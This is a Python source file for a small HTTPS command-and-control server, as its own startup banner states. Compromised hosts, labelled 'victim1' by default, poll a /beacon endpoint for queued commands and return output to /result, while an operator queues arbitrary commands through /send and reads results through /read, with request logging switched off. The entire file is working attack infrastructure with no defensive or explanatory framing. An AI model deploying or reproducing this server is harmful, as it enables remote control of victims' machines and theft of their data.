import ssl, json
from http.server import BaseHTTPRequestHandler, HTTPServer

pending_cmd = {}
cmd_result  = {}

class Handler(BaseHTTPRequestHandler):
    def _read_body(self):
        length = int(self.headers.get("Content-Length", 0))
        return self.rfile.read(length)

    def do_POST(self):
        raw = self._read_body()
        if self.path == "/beacon":
            data  = json.loads(raw.decode("utf-8"))
            agent = data.get("agent", "")
            print(f"[+] Beacon from: {agent}")
            cmd = pending_cmd.pop(agent, "noop")
            out = json.dumps({"cmd": cmd}).encode("utf-8")
            self._send(200, out)
        elif self.path == "/result":
            data   = json.loads(raw.decode("utf-8"))
            agent  = data.get("agent", "")
            output = data.get("output", "")
            cmd_result[agent] = output
            print(f"[<] {agent}: {output[:120]}")
            self._send(200, json.dumps({"status": "ack"}).encode())
        elif self.path == "/send":
            data  = json.loads(raw.decode("utf-8"))
            agent = data.get("agent", "victim1")
            cmd   = data.get("cmd", "whoami")
            pending_cmd[agent] = cmd
            print(f"[>] Queued for {agent}: {cmd}")
            self._send(200, json.dumps({"queued": cmd}).encode())
        else:
            self._send(404, b"not found")

    def do_GET(self):
        if self.path.startswith("/read"):
            agent = "victim1"
            result = cmd_result.get(agent, "(no result yet)")
            self._send(200, json.dumps({"result": result}).encode())
        else:
            self._send(404, b"not found")

    def _send(self, code, body):
        self.send_response(code)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass

if __name__ == "__main__":
    httpd = HTTPServer(("0.0.0.0", 8443), Handler)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain("certificates/server.crt", "certificates/server.key")
    httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
    print("[*] HTTPS PLAIN C2 server listening on 0.0.0.0:8443")
    httpd.serve_forever()
